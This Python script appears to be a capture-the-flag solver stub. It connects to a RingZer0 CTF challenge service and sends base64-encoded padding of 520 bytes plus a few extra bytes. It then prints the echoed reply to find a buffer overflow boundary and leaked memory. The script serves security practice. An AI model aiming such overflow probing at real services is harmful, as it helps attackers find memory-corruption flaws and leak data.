#!/usr/bin/env python3
import base64
import socket
import time

HOST = "challenges.ringzer0ctf.com"
PORT = 10234
BUF_OFF = 520


def recv_prompt(sock):
    data = b""
    sock.settimeout(8)
    while b"Please enter your base 64 string:" not in data:
        chunk = sock.recv(4096)
        if not chunk:
            break
        data += chunk
    return data


def query(payload, timeout=1.0):
    with socket.create_connection((HOST, PORT), timeout=8) as sock:
        recv_prompt(sock)
        sock.sendall(base64.b64encode(payload) + b"\n")
        sock.settimeout(timeout)
        data = b""
        while True:
            try:
                chunk = sock.recv(8192)
            except socket.timeout:
                break
            if not chunk:
                break
            data += chunk
            time.sleep(0.02)
        return data


def echo(reply):
    marker = b"\nYour message is: \n"
    start = reply.find(marker)
    if start < 0:
        return b""
    start += len(marker)
    end = reply.find(b"\nThank you", start)
    if end < 0:
        end = len(reply)
    return reply[start:end]


def main():
    for overwrite in range(0, 9):
        payload = b"A" * BUF_OFF + b"B" * overwrite
        reply = query(payload)
        e = echo(reply)
        extra = e[len(payload):len(payload) + 24]
        print(
            f"overwrite={overwrite} total={len(payload)} "
            f"echo={len(e)} thank={b'Thank you' in reply} "
            f"extra={extra.hex()} tail={e[-32:].hex()}"
        )


if __name__ == "__main__":
    main()
